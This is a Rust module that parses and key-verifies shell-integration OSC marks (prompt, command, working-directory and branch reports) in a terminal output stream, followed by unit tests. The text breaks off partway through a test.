//! The shell-to-app marks in a terminal stream: one scanner, one verifier,
//! one cut.
//!
//! Three kinds of OSC string are read. Every other string is skipped without
//! being buffered.
//!
//! - `133 ; A|B|C|D|G …`: prompt start, end of the prompt, command start,
//!   command end, git branch with the working directory;
//! - `7 ; file://host/path`: working directory;
//! - `7701 ; …`: a report from the shell's line editor.
//!
//! A string starts with `ESC ]`, or with the 8-bit introducer written as
//! UTF-8 (`C2 9D`). It ends with BEL, `ESC \`, a bare ESC (the string ends
//! and the ESC starts the next sequence) or `C2 9C`. CAN and SUB abort it,
//! other C0 controls inside it are dropped, and any other C1 control written
//! as UTF-8 aborts it. The OSC number is read as a number, so `0133` is 133.
//! These are the rules of xterm.js, which parses the same bytes for display.
//!
//! A shell that was given a key ends every mark with it. The two marks whose
//! text is used for more than display, `C` with the command line and `G` with
//! the directory, hold the key three times:
//!
//! ```text
//! 133;G;k=<key>;n=<6 digits>;k=<key>;<branch>[;d=1];cwd=<url>;k=<key>
//! 133;C;k=<key>;n=<6 digits>;k=<key>;cmdline_url=<text>[;t=1][;p=1][;late=1];k=<key>
//! ```
//!
//! `n` is the number of bytes between the second key and the third. One write
//! to a terminal is not atomic: the bytes of another program can land
//! anywhere inside the hook's own. A key at the end proves only who wrote the
//! end. A text between two keys with its length in front, where the length
//! stands between two keys itself, is the shell's from its first byte to its
//! last, because other bytes inside it make it longer.
//!
//! The scanner only observes: [`segment`] hands every input byte on, in
//! order, whatever the marks say. What takes the key out of the bytes is a
//! [`super::KeyCutter`].

use std::ops::Range;

use super::MarkKey;

/// Longest mark body kept, in bytes. The hooks cut a command line at 8192
/// characters and percent-encoding makes at most 12 bytes of one character,
/// so every honest mark fits. A longer body is skipped.
pub const MAX_MARK_BODY: usize = 128 * 1024;

/// A body buffer that grew past this is freed instead of reused.
const REUSE_LIMIT: usize = 8 * 1024;

/// The largest OSC number that is read. A number above it is another string.
const LARGEST_NUMBER: u32 = 7701;

/// The command line a `C` mark reports.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandLine {
    pub text: String,
    /// The hook cut the text at 8192 characters.
    pub truncated: bool,
    /// The shell could only report part of the line.
    pub partial: bool,
    /// Reported at the next prompt, after the command had already run.
    pub late: bool,
}

/// Which hook is talking, from `133;A;v=2;sh=zsh;bp=1`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Integration {
    pub version: u32,
    /// `zsh` or `bash`. Lower-case ASCII letters and digits, at most 16;
    /// empty when the hook sent anything else.
    pub shell: String,
    /// Whether the shell's line editor has bracketed paste on. `None` when
    /// the hook did not say.
    pub bracketed_paste: Option<bool>,
}

/// One mark, already verified against the session's key.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellMark {
    /// `133;A`. `integration` is `None` for a hook that sent no version and
    /// for every mark without the key.
    PromptStart { integration: Option<Integration> },
    /// `133;B`: the prompt text ended and the next cell is the first cell of
    /// the command line. Sent again whenever the shell redraws the prompt.
    /// `keyed`: the mark carried the key, so the shell itself ends its prompt
    /// there.
    CommandStart { keyed: bool },
    /// `133;C`. `command` is `None` when the hook sent no text and for every
    /// mark without the key.
    OutputStart { command: Option<CommandLine> },
    /// `133;D`. `None`: the command finished and its status is unknown.
    CommandEnd { exit_code: Option<i32> },
    /// The shell's working directory. `verified`: it came in the `cwd=` field
    /// of a `133;G` that carried the key. Otherwise it came in an OSC 7.
    Cwd {
        host: String,
        path: String,
        verified: bool,
    },
    /// `133;G`. `name` is `None` outside a repository. `detached`: `name` is
    /// a short commit id. `verified`: the mark carried the key.
    Branch {
        name: Option<String>,
        detached: bool,
        verified: bool,
    },
    /// OSC 7701: the text after `7701;`, without the key and otherwise as
    /// sent. Only marks that carry the key are reported.
    LineReport { body: String },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
enum State {
    #[default]
    Ground,
    /// Ground, after `C2`: `9D` would be the 8-bit OSC introducer.
    GroundC2,
    /// After ESC.
    Esc,
    /// In a string whose number is still being read.
    OscNumber,
    /// In one of the three kinds of string: bytes are kept.
    OscBody,
    /// In any other string, or one that grew too long: bytes are skipped.
    OscSkip,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Family {
    /// OSC 133.
    Prompt,
    /// OSC 7.
    Cwd,
    /// OSC 7701.
    LineEditor,
}

impl Family {
    fn of(number: u32) -> Option<Self> {
        match number {
            133 => Some(Self::Prompt),
            7 => Some(Self::Cwd),
            7701 => Some(Self::LineEditor),
            _ => None,
        }
    }
}

/// Streaming scanner and verifier. Feed it every chunk of one session's
/// output, in order.
///
/// The shell integration ends each mark with `;k=` and the session's key, and
/// encloses the text of `C` and `G` in it (see the module). When such a text
/// is not exactly what the keys enclose, or is the text of the other letter,
/// the mark says nothing of it: a `G` gives no event, and a `C` only tells that
/// a command starts. A parser without a key, and a parser that has not yet seen its key, give
/// every mark the legacy treatment: only the letter and `D`'s exit code are
/// read, working directory and branch are reported as unverified, and line
/// reports are ignored. The first mark that carries the key makes the session
/// verified for good: from then on a mark without the key produces nothing.
///
/// OSC 7 has no room for a key, so it never counts as a mark that carries
/// one: a session that is not verified reports it, as unverified, and a
/// verified session does not. Where it stands says nothing about who sent it.
/// One write to a terminal is not atomic, so the bytes of another program can
/// land inside the hook's own write, directly in front of a keyed mark. The
/// verified working directory is the `cwd=` field of a keyed `133;G`.
///
/// No event holds the key or one half of it, whatever the bytes are.
#[derive(Default)]
pub struct ShellMarkParser {
    state: State,
    /// The OSC number so far; `None` before its first digit.
    number: Option<u32>,
    /// Everything after the number, starting with its `;`.
    body: Vec<u8>,
    /// The previous byte of the string was `C2`, the possible first half of a
    /// C1 control written as UTF-8.
    c2: bool,
    /// The previous byte of the string was ESC: the next byte decides between
    /// `ESC \` and a new sequence.
    esc: bool,
    key: Option<MarkKey>,
    verified: bool,
    /// Every string of the three kinds that ended properly, as
    /// `number;payload` and before any verification: what a terminal hands
    /// to its handler for that number.
    #[cfg(test)]
    strings: Vec<String>,
}

impl std::fmt::Debug for ShellMarkParser {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        // The buffered body can hold the key, so it is not printed.
        f.debug_struct("ShellMarkParser")
            .field("state", &self.state)
            .field("buffered", &self.body.len())
            .field("has_key", &self.key.is_some())
            .field("verified", &self.verified)
            .finish()
    }
}

impl ShellMarkParser {
    /// A parser for a session without a key: every mark gets the legacy
    /// treatment.
    pub fn new() -> Self {
        Self::default()
    }

    /// A parser for a session whose shell was given `key`.
    pub fn with_key(key: Option<MarkKey>) -> Self {
        Self {
            key,
            ..Self::default()
        }
    }

    /// Whether a mark with the session's key has been seen.
    pub fn is_verified(&self) -> bool {
        self.verified
    }

    /// Whether `text`, read from the session's output, shows its key or one
    /// half of it. Such a text stays in Rust.
    ///
    /// One write to a terminal is not atomic. A string that another program
    /// leaves open inside the hook's write goes on to the end of the hook's
    /// mark, and the key is there.
    pub fn shows_key(&self, text: &str) -> bool {
        self.key.as_ref().is_some_and(|key| key.is_in(text))
    }

    /// The mark without the text that shows the key, or nothing where the
    /// text is all it says.
    fn without_key(&self, mut mark: ShellMark) -> Option<ShellMark> {
        let shown = match &mut mark {
            ShellMark::Cwd { host, path, .. } => self.shows_key(host) || self.shows_key(path),
            ShellMark::Branch { name, .. } => {
                name.as_deref().is_some_and(|name| self.shows_key(name))
            }
            ShellMark::LineReport { body } => self.shows_key(body),
            ShellMark::PromptStart { integration } => {
                // A shell name is as long as one half of the key can be.
                integration.take_if(|found| self.shows_key(&found.shell));
                false
            }
            ShellMark::OutputStart { command } => {
                command.take_if(|found| self.shows_key(&found.text));
                false
            }
            ShellMark::CommandStart { .. } | ShellMark::CommandEnd { .. } => false,
        };
        (!shown).then_some(mark)
    }

    pub fn push(&mut self, data: &[u8]) -> Vec<ShellMark> {
        self.push_indexed(data)
            .into_iter()
            .map(|(_, mark)| mark)
            .collect()
    }

    /// Each mark with the number of bytes of `data` that come before it in
    /// the stream. The offsets never decrease.
    pub fn push_indexed(&mut self, data: &[u8]) -> Vec<(usize, ShellMark)> {
        let mut out = Vec::new();
        self.scan(data, &mut out);
        out
    }

    fn scan(&mut self, data: &[u8], out: &mut Vec<(usize, ShellMark)>) {
        let mut i = 0usize;
        while i < data.len() {
            let byte = data[i];
            match self.state {
                State::Ground => {
                    // Plain output: nothing to do until the next byte that
                    // can start a string.
                    match data[i..].iter().position(|&b| b == 0x1b || b == 0xc2) {
                        Some(offset) => {
                            i += offset;
                            self.state = if data[i] == 0x1b {
                                State::Esc
                            } else {
                                State::GroundC2
                            };
                        }
                        None => return,
                    }
                }
                State::GroundC2 => {
                    if byte == 0x9d {
                        self.begin_string();
                    } else {
                        // Look at this byte again: it may be ESC or `C2`.
                        self.state = State::Ground;
                        continue;
                    }
                }
                State::Esc => match byte {
                    b']' => self.begin_string(),
                    0x18 | 0x1a => self.state = State::Ground,
                    // A terminal executes or ignores these without leaving
                    // the escape sequence, and a second ESC starts it again:
                    // `]` can still follow.
                    0x00..=0x1f | 0x7f => {}
                    0xc2 => {
                        self.state = State::Ground;
                        continue;
                    }
                    _ => self.state = State::Ground,
                },
                State::OscNumber | State::OscBody | State::OscSkip => {
                    if self.esc {
                        self.esc = false;
                        if byte == b'\\' {
                            self.end_string(i + 1, out);
                            self.state = State::Ground;
                            i += 1;
                        } else {
                            // A bare ESC ended the string. This byte belongs
                            // to the sequence that ESC started.
                            self.end_string(i, out);
                            self.state = State::Esc;
                        }
                        continue;
                    }
                    if self.c2 {
                        self.c2 = false;
                        if (0x80..=0x9f).contains(&byte) {
                            // A C1 control written as UTF-8. Its first byte
                            // is not part of the body.
                            if self.state == State::OscBody {
                                self.body.pop();
                            }
                            match byte {
                                0x9c => {
                                    self.end_string(i + 1, out);
                                    self.state = State::Ground;
                                }
                                0x9d => {
                                    self.abort_string();
                                    self.begin_string();
                                }
                                _ => self.abort_string(),
                            }
                            i += 1;
                            continue;
                        }
                    }
                    match byte {
                        0x07 => {
                            self.end_string(i + 1, out);
                            self.state = State::Ground;
                        }
                        0x1b => self.esc = true,
                        0x18 | 0x1a => self.abort_string(),
                        // Every other C0 control is dropped and the string
                        // goes on.
                        0x00..=0x1f => {}
                        _ => {
                            self.c2 = byte == 0xc2;
                            match self.state {
                                State::OscNumber => self.number_step(byte),
                                State::OscBody if self.body.len() >= MAX_MARK_BODY => {
                                    self.skip_string();
                                }
                                State::OscBody => self.body.push(byte),
                                _ => {}
                            }
                        }
                    }
                }
            }
            i += 1;
        }
    }

    fn begin_string(&mut self) {
        self.state = State::OscNumber;
        self.number = None;
        self.body.clear();
        self.c2 = false;
        self.esc = false;
    }

    /// One byte of the OSC number, or the byte that ends it. Decides as early
    /// as possible whether the string is one of the three kinds.
    fn number_step(&mut self, byte: u8) {
        match byte {
            b'0'..=b'9' => {
                let number = self.number.unwrap_or(0) * 10 + u32::from(byte - b'0');
                if number > LARGEST_NUMBER {
                    self.skip_string();
                } else {
                    self.number = Some(number);
                }
            }
            b';' if self.number.and_then(Family::of).is_some() => {
                self.body.push(byte);
                self.state = State::OscBody;
            }
            _ => self.skip_string(),
        }
    }

    /// The rest of this string is of no interest.
    fn skip_string(&mut self) {
        self.forget_body();
        self.state = State::OscSkip;
    }

    /// The string was cut off and nothing of it counts.
    fn abort_string(&mut self) {
        self.forget_body();
        self.state = State::Ground;
    }

    /// Empties the body buffer, and frees it when a long body made it large.
    fn forget_body(&mut self) {
        if self.body.capacity() > REUSE_LIMIT {
            self.body = Vec::new();
        } else {
            self.body.clear();
        }
    }

    /// The string ended properly; `end` bytes of the chunk belong to it and
    /// to what came before it.
    fn end_string(&mut self, end: usize, out: &mut Vec<(usize, ShellMark)>) {
        let family = match self.state {
            State::OscBody => self.number.and_then(Family::of),
            _ => None,
        };
        let body = std::mem::take(&mut self.body);
        #[cfg(test)]
        {
            if let (Some(_), Some(number)) = (family, self.number) {
                self.strings
                    .push(format!("{number}{}", String::from_utf8_lossy(&body)));
            }
        }
        if let Some(family) = family {
            let (fields, keyed) = match family {
                // OSC 7 has no key field: all of it is the directory.
                Family::Cwd => (&body[..], false),
                _ => self.split_key(&body),
            };
            self.verified |= keyed;
            if keyed || !self.verified {
                let marks = match family {
                    Family::Prompt if keyed => self.parse_keyed_prompt_mark(fields),
                    _ => parse_mark(family, fields, keyed),
                };
                out.extend(
                    marks
                        .into_iter()
                        .flatten()
                        .filter_map(|mark| self.without_key(mark))
                        .map(|mark| (end, mark)),
                );
            }
        }
        self.body = body;
        self.forget_body();
    }

    /// Splits the key field off the end of a body. The key is tested before
    /// anything else is read, so the check depends on no decoding.
    fn split_key<'a>(&self, body: &'a [u8]) -> (&'a [u8], bool) {
        let Some(key) = &self.key else {
            return (body, false);
        };
        let Some(split) = body.len().checked_sub(MarkKey::FIELD_LEN) else {
            return (body, false);
        };
        let (fields, field) = body.split_at(split);
        if key.matches_field(field) {
            (fields, true)
        } else {
            (body, false)
        }
    }

    /// The marks of an OSC 133 that ends with the key. `fields` is what
    /// follows the number, without that key.
    fn parse_keyed_prompt_mark(&self, fields: &[u8]) -> [Option<ShellMark>; 2] {
        let (letter, rest) = match fields {
            [b';', letter @ (b'C' | b'G'), rest @ ..] if matches!(rest, [] | [b';', ..]) => {
                (letter, rest)
            }
            _ => return parse_mark(Family::Prompt, fields, true),
        };
        let content = self.enclosed(rest).map(String::from_utf8_lossy);
        // Nothing between the keys says which letter was in front of them, and
        // another program can put its own there. But only a `G` has a
        // directory, and the first field may be a name somebody chose.
        let content = content.as_deref().filter(|content| {
            let has_directory = content
                .split(';')
                .skip(1)
                .any(|field| field.starts_with("cwd="));
            has_directory == (*letter == b'G')
        });
        match (letter, content) {
            (b'C', None) => [Some(ShellMark::OutputStart { command: None }), None],
            (b'C', content) => [parse_prompt_mark("C", content, true), None],
            (_, None) => [None, None],
            (_, Some(text)) => [
                parse_branch_cwd(text),
                parse_prompt_mark("G", content, true),
            ],
        }
    }

    /// The content of `;k=<key>;n=<6 digits>;k=<key>;<content>`, if there are
    /// exactly as many bytes of it as the digits say.
    fn enclosed<'a>(&self, fields: &'a [u8]) -> Option<&'a [u8]> {
        let rest = self.after_key(fields)?.strip_prefix(b";n=")?;
        let (digits, rest) = rest.split_at_checked(6)?;
        if !digits.iter().all(u8::is_ascii_digit) {
            return None;
        }
        let length = digits
            .iter()
            .fold(0, |length, digit| length * 10 + usize::from(digit - b'0'));
        let content = self.after_key(rest)?.strip_prefix(b";")?;
        (content.len() == length).then_some(content)
    }

    /// What follows the key field at the start of `fields`.
    fn after_key<'a>(&self, fields: &'a [u8]) -> Option<&'a [u8]> {
        let (field, rest) = fields.split_at_checked(MarkKey::FIELD_LEN)?;
        self.key.as_ref()?.matches_field(field).then_some(rest)
    }
}

/// The marks of one string, in the order they are reported. `fields` is what
/// follows the number, without the key.
fn parse_mark(family: Family, fields: &[u8], keyed: bool) -> [Option<ShellMark>; 2] {
    let text = String::from_utf8_lossy(fields.strip_prefix(b";").unwrap_or(fields));
    match family {
        Family::Prompt => {
            let (letter, rest) = match text.split_once(';') {
                Some((letter, rest)) => (letter, Some(rest)),
                None => (&text[..], None),
            };
            [parse_prompt_mark(letter, rest, keyed), None]
        }
        Family::Cwd => [parse_cwd(&text, false), None],
        Family::LineEditor => {
            let report = keyed.then(|| ShellMark::LineReport {
                body: text.into_owned(),
            });
            [report, None]
        }
    }
}

/// `rest` is what follows the letter and its `;`, without the key. Only a
/// keyed mark has its parameters read.
fn parse_prompt_mark(letter: &str, rest: Option<&str>, keyed: bool) -> Option<ShellMark> {
    let mut fields = rest.into_iter().flat_map(|rest| rest.split(';'));
    match letter {
        "A" => {
            let (mut version, mut shell, mut bracketed_paste) = (None, String::new(), None);
            for field in fields {
                if field == "k=s" {
                    // kitty marks a continuation prompt this way: not a new
                    // prompt.
                    return None;
                }
                if !keyed {
                    continue;
                }
                if let Some(value) = field.strip_prefix("v=") {
                    version = parse_version(value);
                } else if let Some(value) = field.strip_prefix("sh=") {
                    if is_shell_name(value) {
                        shell = value.to_string();
                    }
                } else if let Some(value) = field.strip_prefix("bp=") {
                    bracketed_paste = match value {
                        "1" => Some(true),
                        "0" => Some(false),
                        _ => None,
                    };
                }
            }
            Some(ShellMark::PromptStart {
                integration: version.map(|version| Integration {
                    version,
                    shell,
                    bracketed_paste,
                }),
            })
        }
        "B" => Some(ShellMark::CommandStart { keyed }),
        "C" => {
            let mut text = None;
            let (mut truncated, mut partial, mut late) = (false, false, false);
            if keyed {
                for field in fields {
                    if let Some(value) = field.strip_prefix("cmdline_url=") {
                        text = Some(percent_decode(value));
                    } else if field == "t=1" {
                        truncated = true;
                    } else if field == "p=1" {
                        partial = true;
                    } else if field == "late=1" {
                        late = true;
                    }
                }
            }
            Some(ShellMark::OutputStart {
                command: text.map(|text| CommandLine {
                    text,
                    truncated,
                    partial,
                    late,
                }),
            })
        }
        "D" => Some(ShellMark::CommandEnd {
            exit_code: fields.next().and_then(parse_exit_code),
        }),
        "G" => {
            let name = fields.next().unwrap_or("");
            if !keyed && is_key_field(name) {
                return None;
            }
            let name = percent_decode(name);
            let name = (!name.is_empty()).then_some(name);
            Some(ShellMark::Branch {
                detached: name.is_some() && fields.any(|field| field == "d=1"),
                name,
                verified: keyed,
            })
        }
        _ => None,
    }
}

/// Whether a field reads `k=<key>`, for any key. That is how the text of a
/// `G` starts whose shell has a key when this session does not know it.
fn is_key_field(field: &str) -> bool {
    field
        .strip_prefix("k=")
        .is_some_and(|digits| MarkKey::from_hex(digits).is_some())
}

/// The directory in the `cwd=` field of a keyed `133;G`. `content` is what
/// its keys enclose.
///
/// The first field is the branch, whatever it looks like. The hook sends the
/// field once, so a mark with two gives no directory.
fn parse_branch_cwd(content: &str) -> Option<ShellMark> {
    let (_branch, fields) = content.split_once(';')?;
    let mut urls = fields
        .split(';')
        .filter_map(|field| field.strip_prefix("cwd="));
    match (urls.next(), urls.next()) {
        (Some(url), None) => parse_cwd(url, true),
        _ => None,
    }
}

/// `file://host/path`, host and path percent-encoded.
fn parse_cwd(url: &str, verified: bool) -> Option<ShellMark> {
    let rest = url.strip_prefix("file://")?;
    let (host, path) = rest.split_at(rest.find('/')?);
    Some(ShellMark::Cwd {
        host: percent_decode(host),
        path: percent_decode(path),
        verified,
    })
}

/// An optional sign and decimal digits that fit an `i32`. Spaces around
/// them are allowed.
fn parse_exit_code(field: &str) -> Option<i32> {
    field.trim_matches(' ').parse().ok()
}

/// Decimal digits that fit a `u32`.
fn parse_version(value: &str) -> Option<u32> {
    if value.is_empty() || !value.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    value.parse().ok()
}

fn is_shell_name(value: &str) -> bool {
    value.len() <= 16
        && value
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
}

/// Percent-decodes to bytes, then reads them as UTF-8 with U+FFFD for what
/// is not. A `%` that two hex digits do not follow stays as it is.
fn percent_decode(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        let escaped = match bytes.get(i + 1..i + 3) {
            Some([high, low]) if bytes[i] == b'%' => hex_value(*high).zip(hex_value(*low)),
            _ => None,
        };
        match escaped {
            Some((high, low)) => {
                out.push(high << 4 | low);
                i += 3;
            }
            None => {
                out.push(bytes[i]);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex_value(digit: u8) -> Option<u8> {
    match digit {
        b'0'..=b'9' => Some(digit - b'0'),
        b'a'..=b'f' => Some(digit - b'a' + 10),
        b'A'..=b'F' => Some(digit - b'A' + 10),
        _ => None,
    }
}

/// A piece of a chunk, in stream order.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Segment {
    /// Bytes to hand on unchanged: a range of the chunk given to [`segment`].
    Data(Range<usize>),
    /// A mark. Every byte before it in the stream is in an earlier `Data`
    /// segment, and no later byte is.
    Mark(ShellMark),
}

/// Cuts a chunk at its marks. The `Data` segments are contiguous, start at 0
/// and end at `data.len()`: joined, they are `data`, for any input and any
/// chunking, by construction. Marks come in stream order, each after every
/// byte up to and including its terminator and before any byte after it.
pub fn segment(parser: &mut ShellMarkParser, data: &[u8]) -> Vec<Segment> {
    cut(data.len(), parser.push_indexed(data))
}

/// Lays marks out over a chunk of `len` bytes. Whatever the offsets are, the
/// `Data` segments are contiguous and cover the chunk exactly once, so the
/// bytes handed on never depend on where the scanner saw a mark.
fn cut(len: usize, marks: Vec<(usize, ShellMark)>) -> Vec<Segment> {
    let mut out = Vec::with_capacity(2 * marks.len() + 1);
    let mut cursor = 0;
    for (end, mark) in marks {
        let end = end.min(len);
        if end > cursor {
            out.push(Segment::Data(cursor..end));
            cursor = end;
        }
        out.push(Segment::Mark(mark));
    }
    if cursor < len {
        out.push(Segment::Data(cursor..len));
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The key of every keyed session in these tests and in the vector file.
    const KEY: &str = "000102030405060708090a0b0c0d0e0f";

    fn keyed_parser() -> ShellMarkParser {
        ShellMarkParser::with_key(MarkKey::from_hex(KEY))
    }

    /// A session that has already seen a mark with its key.
    fn verified_parser() -> ShellMarkParser {
        let mut parser = keyed_parser();
        assert_eq!(
            parser.push(&mark("133;B")),
            vec![ShellMark::CommandStart { keyed: true }]
        );
        assert!(parser.is_verified());
        parser
    }

    /// What a session without a key reports.
    fn legacy(bytes: &[u8]) -> Vec<ShellMark> {
        ShellMarkParser::new().push(bytes)
    }

    /// What a session with the key reports.
    fn keyed(bytes: &[u8]) -> Vec<ShellMark> {
        keyed_parser().push(bytes)
    }

    /// A string as a hook without the key writes it.
    fn osc(body: &str) -> Vec<u8> {
        format!("\x1b]{body}\x07").into_bytes()
    }

    /// A mark as a hook with the key writes it: the text of a `C` and a `G`
    /// between two keys, with its length in front.
    fn mark(body: &str) -> Vec<u8> {
        match body.split_at_checked(6) {
            Some((letter @ ("133;C;" | "133;G;"), text)) => signed(&format!(
                "{letter}k={KEY};n={:06};k={KEY};{text}",
                text.len()
            )),
            _ => signed(body),
        }
    }

    /// A string with the key at its end and nowhere else.
    fn signed(body: &str) -> Vec<u8> {
        osc(&format!("{body};k={KEY}"))
    }

    fn stream(parts: &[Vec<u8>]) -> Vec<u8> {
        parts.concat()
    }

    fn prompt() -> ShellMark {
        ShellMark::PromptStart { integration: None }
    }

    fn prompt_v2(shell: &str, bracketed_paste: Option<bool>) -> ShellMark {
        ShellMark::PromptStart {
            integration: Some(Integration {
                version: 2,
                shell: shell.into(),
                bracketed_paste,
            }),
        }
    }

    fn output(text: &str) -> ShellMark {
        ShellMark::OutputStart {
            command: Some(CommandLine {
                text: text.into(),
                truncated: false,
                partial: false,
                late: false,
            }),
        }
    }

    fn end(exit_code: Option<i32>) -> ShellMark {
        ShellMark::CommandEnd { exit_code }
    }

    fn cwd(host: &str, path: &str, verified: bool) -> ShellMark {
        ShellMark::Cwd {
            host: host.into(),
            path: path.into(),
            verified,
        }
    }

    fn branch(name: &str, detached: bool, verified: bool) -> ShellMark {
        ShellMark::Branch {
            name: (!name.is_empty()).then(|| name.to_string()),
            detached,
            verified,
        }
    }

    fn report(body: &str) -> ShellMark {
        ShellMark::LineReport { body: body.into() }
    }

    #[test]
    fn one_prompt_of_a_hook_without_the_key() {
        let got = legacy(
            b"\x1b]133;D;130\x07\x1b]7;file://web1/home/me/sp%20ace%23q%3F\x07\x1b]133;G;feat/x\x07\x1b]133;A\x07zp% \x1b]133;B\x07",
        );
        assert_eq!(
            got,
            vec![
                end(Some(130)),
                cwd("web1", "/home/me/sp ace#q?", false),
                branch("feat/x", false, false),
                prompt(),
                ShellMark::CommandStart { keyed: false },
            ]
        );
    }

    #[test]
    fn one_prompt_of_a_hook_with_the_key() {
        let bytes = stream(&[
            mark("133;D;130"),
            osc("7;file://web1/home/me/sp%20ace%23q%3F"),
            mark("133;G;feat/x;cwd=file://web1/home/me/sp%20ace%23q%3F"),
            mark("133;A;v=2;sh=zsh;bp=1"),
            b"zp% ".to_vec(),
            mark("133;B"),
            b"ls\r\n".to_vec(),
            mark("133;C;cmdline_url=ls"),
        ]);
        let mut parser = keyed_parser();
        assert!(!parser.is_verified());
        assert_eq!(
            parser.push(&bytes),
            vec![
                end(Some(130)),
                cwd("web1", "/home/me/sp ace#q?", true),
                branch("feat/x", false, true),
                prompt_v2("zsh", Some(true)),
                ShellMark::CommandStart { keyed: true },
                output("ls"),
            ]
        );
        assert!(parser.is_verified());
    }

    #[test]
    fn command_text_is_percent_decoded() {
        // (what follows "cmdline_url=" on the wire, the command line)
        let vectors: &[(&str, &str)] = &[
            ("echo hi", "echo hi"),
            ("echo 50%25 done%3B ok", "echo 50% done; ok"),
            (
                "for i in 1 2%3B do%0Aecho L$i%0Adone",
                "for i in 1 2; do\necho L$i\ndone",
            ),
            ("printf '%09%1B[31m%01'", "printf '\t\x1b[31m\x01'"),
            ("echo %C3%A9 %E6%97%A5%E6%9C%AC", "echo é 日本"),
            ("echo é 日本", "echo é 日本"),
            ("echo %C2%9C", "echo \u{9c}"),
            ("a%zzb%", "a%zzb%"),
            ("%FF%FE", "\u{fffd}\u{fffd}"),
            ("", ""),
        ];
        for (wire, want) in vectors {
            let bytes = mark(&format!("133;C;cmdline_url={wire}"));
            assert_eq!(keyed(&bytes), vec![output(want)], "wire {wire:?}");
            // Without the key the text is not read at all.
            assert_eq!(
                legacy(&bytes),
                vec![ShellMark::OutputStart { command: None }],
                "wire {wire:?}"
            );
        }
        assert_eq!(
            keyed(&mark("133;C")),
            vec![ShellMark::OutputStart { command: None }]
        );
        assert_eq!(
            keyed(&mark("133;C;cmdline_url=x;t=1;p=1;late=1;future=7")),
            vec![ShellMark::OutputStart {
                command: Some(CommandLine {
                    text: "x".into(),
                    truncated: true,
                    partial: true,
                    late: true,
                }),
            }]
        );
    }

    #[test]
    fn branch_and_working_directory() {
        assert_eq!(legacy(b"\x1b]133;G;\x07"), vec![branch("", false, false)]);
        assert_eq!(
            legacy(b"\x1b]133;G;e30ff8b;d=1\x07"),
            vec![branch("e30ff8b", true, false)]
        );
        // No name: there is nothing that could be detached.
        assert_eq!(
            legacy(b"\x1b]133;G;;d=1\x07"),
            vec![branch("", false, false)]
        );
        assert_eq!(
            legacy(b"\x1b]133;G;a%20b%3Bc%25\x07"),
            vec![branch("a b;c%", false, false)]
        );
        assert_eq!(
            keyed(&mark("133;G;e30ff8b;d=1;cwd=")),
            vec![branch("e30ff8b", true, true)]
        );
        assert_eq!(keyed(&mark("133;G;;cwd=")), vec![branch("", false, true)]);
        assert_eq!(legacy(b"\x1b]7;file:///\x07"), vec![cwd("", "/", false)]);
        assert_eq!(
            legacy(b"\x1b]7;file://h%2Fx/a;b%zz\x07"),
            vec![cwd("h/x", "/a;b%zz", false)]
        );
        for not_a_file_url in [
            "7;kitty-shell-cwd://h/p",
            "7;file://host",
            "7;/home/me",
            "7;FILE://h/p",
            "7;",
        ] {
            assert_eq!(legacy(&osc(not_a_file_url)), vec![], "{not_a_file_url}");
        }
    }

    #[test]
    fn exit_codes_and_foreign_parameters() {
        let exit = |text: &str| legacy(&osc(text));
        assert_eq!(exit("133;D"), vec![end(None)]);
        assert_eq!(exit("133;D;"), vec![end(None)]);
        assert_eq!(exit("133;D;0"), vec![end(Some(0))]);
        assert_eq!(exit("133;D;-1"), vec![end(Some(-1))]);
        assert_eq!(exit("133;D;+7"), vec![end(Some(7))]);
        assert_eq!(exit("133;D; 7 "), vec![end(Some(7))]);
        assert_eq!(exit("133;D;99999999999"), vec![end(None)]);
        assert_eq!(exit("133;D;2147483647"), vec![end(Some(i32::MAX))]);
        assert_eq!(exit("133;D;2147483648"), vec![end(None)]);
        assert_eq!(exit("133;D;1;err=x"), vec![end(Some(1))]);
        assert_eq!(exit("133;D;0x10"), vec![end(None)]);
        assert_eq!(keyed(&mark("133;D")), vec![end(None)]);
        assert_eq!(keyed(&mark("133;D;130")), vec![end(Some(130))]);

        // kitty marks a continuation prompt with k=s.
        assert_eq!(legacy(b"\x1b]133;A;k=s\x07"), vec![]);
        assert_eq!(keyed(&mark("133;A;v=2;k=s")), vec![]);
        assert_eq!(legacy(b"\x1b]133;A;click_events=1\x07"), vec![prompt()]);

        // The tag of the hooks. One that cannot be read degrades to "unknown
        // integration", never to an error.
        assert_eq!(
            keyed(&mark("133;A;v=2;sh=zsh")),
            vec![prompt_v2("zsh", None)]
        );
        assert_eq!(
            keyed(&mark("133;A;sh=bash;v=2;future=1;bp=0")),
            vec![prompt_v2("bash", Some(false))]
        );
        assert_eq!(
            keyed(&mark("133;A;v=2;sh=zsh;bp=yes")),
            vec![prompt_v2("zsh", None)]
        );
        assert_eq!(
            keyed(&mark("133;A;v=2;sh=Z%20SH")),
            vec![prompt_v2("", None)]
        );
        assert_eq!(keyed(&mark("133;A;v=two;sh=zsh")), vec![prompt()]);
        assert_eq!(keyed(&mark("133;A;v=+2;sh=zsh")), vec![prompt()]);
        assert_eq!(keyed(&mark("133;A;sh=zsh")), vec![prompt()]);
        // Without the key the tag is not read.
        assert_eq!(legacy(b"\x1b]133;A;v=2;sh=zsh;bp=1\x07"), vec![prompt()]);

        // One letter, exactly, and only these five.
        assert_eq!(
            legacy(b"\x1b]133;P;k=r\x07\x1b]133;AB\x07\x1b]133;a\x07\x1b]133; A\x07\x1b]133;\x07\x1b]133\x07"),
            vec![]
        );
    }

    #[test]
    fn the_osc_number_is_read_as_a_number() {
        assert_eq!(legacy(b"\x1b]0133;A;v=2;sh=zsh\x07"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b]0000133;D;0\x07"), vec![end(Some(0))]);
        assert_eq!(
            legacy(b"\x1b]07;file://h/tmp\x07"),
